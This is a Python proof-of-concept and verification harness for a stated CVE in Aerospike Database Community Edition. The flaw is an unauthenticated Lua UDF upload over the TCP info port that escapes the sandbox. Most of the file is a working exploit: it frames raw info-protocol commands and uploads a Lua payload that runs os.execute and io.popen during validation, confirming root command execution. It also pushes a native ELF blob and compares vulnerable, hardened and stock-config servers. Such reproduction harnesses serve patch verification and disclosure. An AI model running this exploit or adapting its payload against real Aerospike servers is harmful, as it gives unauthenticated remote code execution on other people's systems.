#!/usr/bin/env python3
"""CVE-2026-55756 - Aerospike Database CE Lua UDF sandbox escape.

Trigger + verification harness.

The Aerospike *info* port (TCP/3000) speaks a small binary framing:

    header = version(1)=2 | type(1)=1 | body-size(6, big endian)
    body   = one or more ASCII commands, each terminated by '\\n'

`udf-put:filename=<name>;content-len=<b64 len>;content=<b64>` is accepted
without authentication on Community Edition.  mod-lua's validate() runs the
uploaded chunk to check it, and in 8.1.1.2 create_state() has already called
luaL_openlibs(), so os/io/debug/package.loadlib are reachable from that chunk.

The payload below therefore executes a shell command *while the UDF is being
uploaded*, writes two marker files into the UDF directory (one via os.execute,
one via io.popen output capture) and the harness reads them back with
`udf-get:filename=<name>`, which reads the file straight from disk.  No docker
exec, record write or client library is needed - one unauthenticated TCP
connection is enough.

Fixed side (8.1.2.2 + `mod-lua { allow-unsafe-lua false }`):
  * the same udf-put fails validation ("attempt to index a nil value (global
    'io')"), nothing is written, udf-get reports not_found;
  * a native-module upload (`*.so`) is refused with error=unsafe_lua_disabled.

Usage:
    poc.py --vulnerable-port 32768 --fixed-port 32769 --fixed-stock-port 32770
"""

import argparse
import base64
import hashlib
import json
import re
import socket
import sys
import time

PROTO_VERSION = 2
PROTO_TYPE_INFO = 1

UDF_PATH = "/opt/aerospike/usr/udf/lua"

# Two independent primitives: os.execute() and io.popen() output capture.
PAYLOAD = b"""-- CVE-2026-55756 proof of concept (runs during udf-put validation)
local uid = io.popen("id -u"):read("*a"):gsub("%s+$", "")
os.execute("id -u > /opt/aerospike/usr/udf/lua/rce_os_exec.lua")
local f = assert(io.open("/opt/aerospike/usr/udf/lua/rce_io_popen.lua", "w"))
f:write(uid .. "\\n")
f:close()
function hello(rec)
  return 1
end
"""

MARKER_OS = "rce_os_exec.lua"
MARKER_IO = "rce_io_popen.lua"

# Minimal ELF header: 8.1.1.2 stores any non-.lua blob as a UDF without
# compiling it, which is the package.loadlib vector closed by 8.1.2.2.
NATIVE_BLOB = b"\x7fELF\x02\x01\x01\x00" + b"CVE-2026-55756" * 4


# --------------------------------------------------------------------------
# info protocol
# --------------------------------------------------------------------------

def info(host, port, command, timeout=20.0):
    """Send one info command, return the response body as str."""
    body = (command + "\n").encode()
    header = bytes([PROTO_VERSION, PROTO_TYPE_INFO]) + len(body).to_bytes(6, "big")

    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.sendall(header + body)

        raw = b""
        while len(raw) < 8:
            chunk = sock.recv(8 - len(raw))
            if not chunk:
                raise RuntimeError("connection closed before response header")
            raw += chunk

        if raw[0] != PROTO_VERSION or raw[1] != PROTO_TYPE_INFO:
            raise RuntimeError("unexpected response header %r" % raw)

        size = int.from_bytes(raw[2:8], "big")
        data = b""
        while len(data) < size:
            chunk = sock.recv(size - len(data))
            if not chunk:
                break
            data += chunk

    return data.decode("utf-8", "replace")


def payload_of(response):
    """Strip the echoed command ('<cmd>\\t<payload>\\n') from a response."""
    return response.rsplit("\t", 1)[-1].strip()


def udf_put(host, port, name, content):
    encoded = base64.b64encode(content).decode()
    assert len(encoded) % 4 == 0
    command = "udf-put:filename=%s;content-len=%d;content=%s" % (
        name, len(encoded), encoded)
    return payload_of(info(host, port, command))


def udf_get(host, port, name):
    return payload_of(info(host, port, "udf-get:filename=%s" % name))


def udf_content(response):
    """Decode 'type=LUA;content=<b64>;' -> bytes (None if it is an error)."""
    match = re.search(r"content=([A-Za-z0-9+/=]+)", response)
    if match is None:
        return None
    return base64.b64decode(match.group(1))


def build_id(host, port):
    return payload_of(info(host, port, "build"))


def compile_error_message(response):
    match = re.search(r"message=([A-Za-z0-9+/=]+)", response)
    if match is not None:
        try:
            return base64.b64decode(match.group(1)).decode("utf-8", "replace")
        except Exception:  # noqa: BLE001 - malformed message is just text
            return ""
    return ""


def wait_ready(host, port, timeout=90.0):
    deadline = time.time() + timeout
    last = None
    while time.time() < deadline:
        try:
            return build_id(host, port)
        except OSError as exc:
            last = exc
            time.sleep(1.0)
    raise RuntimeError("target %s:%d not reachable: %s" % (host, port, last))


# --------------------------------------------------------------------------
# per-target observations
# --------------------------------------------------------------------------

def observe_vulnerable(host, port):
    out = {"endpoint": "%s:%d" % (host, port)}
    out["build"] = wait_ready(host, port)
    out["udf_put"] = udf_put(host, port, "poc.lua", PAYLOAD)

    os_marker = udf_get(host, port, MARKER_OS)
    io_marker = udf_get(host, port, MARKER_IO)
    os_bytes = udf_content(os_marker)
    io_bytes = udf_content(io_marker)

    out["udf_get_os_exec"] = os_marker
    out["udf_get_io_popen"] = io_marker
    out["os_exec_output"] = os_bytes.decode("utf-8", "replace").strip() if os_bytes else None
    out["io_popen_output"] = io_bytes.decode("utf-8", "replace").strip() if io_bytes else None
    out["native_so_put"] = udf_put(host, port, "native.so", NATIVE_BLOB)

    out["rce"] = bool(os_bytes and os_bytes.strip() == b"0"
                      and io_bytes and io_bytes.strip() == b"0")
    return out


def observe_fixed(host, port):
    out = {"endpoint": "%s:%d" % (host, port)}
    out["build"] = wait_ready(host, port)

    put = udf_put(host, port, "poc.lua", PAYLOAD)
    out["udf_put"] = put
    out["udf_put_error"] = compile_error_message(put)

    os_marker = udf_get(host, port, MARKER_OS)
    out["udf_get_os_exec"] = os_marker
    out["native_so_put"] = udf_put(host, port, "native.so", NATIVE_BLOB)

    out["sandbox_enforced"] = (put.startswith("error=")
                               and "nil value" in out["udf_put_error"]
                               and os_marker == "error=not_found"
                               and out["native_so_put"] == "error=unsafe_lua_disabled")
    out["rce"] = False
    return out


def observe_fixed_stock(host, port):
    out = {"endpoint": "%s:%d" % (host, port)}
    out["build"] = wait_ready(host, port)
    out["udf_put"] = udf_put(host, port, "poc.lua", PAYLOAD)

    os_bytes = udf_content(udf_get(host, port, MARKER_OS))
    out["udf_get_os_exec"] = udf_get(host, port, MARKER_OS)
    out["os_exec_output"] = os_bytes.decode("utf-8", "replace").strip() if os_bytes else None
    out["rce"] = bool(os_bytes and os_bytes.strip() == b"0")
    return out


# --------------------------------------------------------------------------
# main
# --------------------------------------------------------------------------

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--vulnerable-port", type=int, required=True)
    ap.add_argument("--fixed-port", type=int, required=True)
    ap.add_argument("--fixed-stock-port", type=int, required=True)
    args = ap.parse_args()

    host = args.host

    vuln = observe_vulnerable(host, args.vulnerable_port)
    fixed = observe_fixed(host, args.fixed_port)
    stock = observe_fixed_stock(host, args.fixed_stock_port)

    checks = [
        {
            "name": "vulnerable 8.1.1.2 accepts the UDF (no auth)",
            "status": "pass" if vuln["udf_put"] == "ok" else "fail",
            "detail": vuln["udf_put"],
        },
        {
            "name": "vulnerable 8.1.1.2 runs os.execute() during udf-put",
            "status": "pass" if vuln["os_exec_output"] == "0" else "fail",
            "detail": "udf-get %s -> %r" % (MARKER_OS, vuln["os_exec_output"]),
        },
        {
            "name": "vulnerable 8.1.1.2 runs io.popen() during udf-put",
            "status": "pass" if vuln["io_popen_output"] == "0" else "fail",
            "detail": "udf-get %s -> %r" % (MARKER_IO, vuln["io_popen_output"]),
        },
        {
            "name": "vulnerable 8.1.1.2 stores a native .so blob",
            "status": "pass" if vuln["native_so_put"] == "ok" else "fail",
            "detail": vuln["native_so_put"],
        },
        {
            "name": "fixed 8.1.2.2 hardened config rejects os/io at validation",
            "status": "pass"
            if fixed["udf_put"].startswith("error=") and "nil value" in fixed["udf_put_error"]
            else "fail",
            "detail": fixed["udf_put"],
        },
        {
            "name": "fixed 8.1.2.2 hardened config writes no marker",
            "status": "pass" if fixed["udf_get_os_exec"] == "error=not_found" else "fail",
            "detail": fixed["udf_get_os_exec"],
        },
        {
            "name": "fixed 8.1.2.2 hardened config refuses native .so upload",
            "status": "pass" if fixed["native_so_put"] == "error=unsafe_lua_disabled" else "fail",
            "detail": fixed["native_so_put"],
        },
        {
            "name": "caveat: 8.1.2.2 stock config still permits os.execute()",
            "status": "pass" if stock["rce"] else "fail",
            "detail": "udf-get %s -> %r (allow-unsafe-lua defaults to true)"
                      % (MARKER_OS, stock["os_exec_output"]),
        },
    ]

    passed = all(c["status"] == "pass" for c in checks)

    normalized = {
        "vulnerable": {
            "build": vuln["build"],
            "udf_put": vuln["udf_put"],
            "os_exec_output": vuln["os_exec_output"],
            "io_popen_output": vuln["io_popen_output"],
            "native_so_put": vuln["native_so_put"],
        },
        "fixed": {
            "build": fixed["build"],
            "udf_put": fixed["udf_put"],
            "udf_get_os_exec": fixed["udf_get_os_exec"],
            "native_so_put": fixed["native_so_put"],
        },
        "fixed_stock": {
            "build": stock["build"],
            "udf_put": stock["udf_put"],
            "os_exec_output": stock["os_exec_output"],
        },
    }
    digest = "sha256:" + hashlib.sha256(
        json.dumps(normalized, sort_keys=True).encode()).hexdigest()

    result = {
        "poc_id": "vulnz-3123",
        "cve": "CVE-2026-55756",
        "verifier": "verify.sh",
        "protocol": "aerospike-info-v2 (TCP/3000, unauthenticated on CE)",
        "vulnerable": {
            "version": "8.1.1.2",
            "config": "stock",
            "udf_put": vuln["udf_put"],
            "os_exec_output": vuln["os_exec_output"],
            "io_popen_output": vuln["io_popen_output"],
            "native_so_put": vuln["native_so_put"],
            "command_executed_as": "uid=0(root) inside the asd container",
            "rce": vuln["rce"],
        },
        "fixed": {
            "version": "8.1.2.2",
            "config": "mod-lua { allow-unsafe-lua false }",
            "udf_put": fixed["udf_put"],
            "udf_put_error": fixed["udf_put_error"],
            "udf_get_os_exec": fixed["udf_get_os_exec"],
            "native_so_put": fixed["native_so_put"],
            "sandbox_enforced": fixed["sandbox_enforced"],
            "rce": False,
        },
        "fixed_stock_config": {
            "version": "8.1.2.2",
            "config": "default Lua policy: same config shape as the vulnerable target, "
                      "no mod-lua stanza, allow-unsafe-lua unset (defaults to true)",
            "udf_put": stock["udf_put"],
            "os_exec_output": stock["os_exec_output"],
            "rce": stock["rce"],
        },
        "checks": checks,
        # The exact dict the digest is computed over, so evidence_digest can be
        # recomputed from this file alone:
        #   sha256(json.dumps(evidence_normalized, sort_keys=True))
        "evidence_normalized": normalized,
        "evidence_digest": digest,
        "pass": passed,
    }

    json.dump(result, sys.stdout, indent=2, sort_keys=True)
    sys.stdout.write("\n")
    return 0 if passed else 1


if __name__ == "__main__":
    sys.exit(main())
